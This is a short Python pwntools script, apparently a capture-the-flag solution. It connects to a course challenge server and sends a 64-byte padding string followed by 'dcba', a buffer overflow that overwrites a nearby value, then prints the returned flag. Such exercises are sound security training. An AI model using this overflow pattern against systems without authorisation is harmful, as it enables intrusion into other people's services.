from pwn import *

LINK = 'mustard.stt.rnl.tecnico.ulisboa.pt'
PORT = 25152

s = remote(LINK, PORT)
s.sendline("a"*64 + "dcba")
flag = s.recvuntil(b"}").decode()
print(f"Flag: {flag}")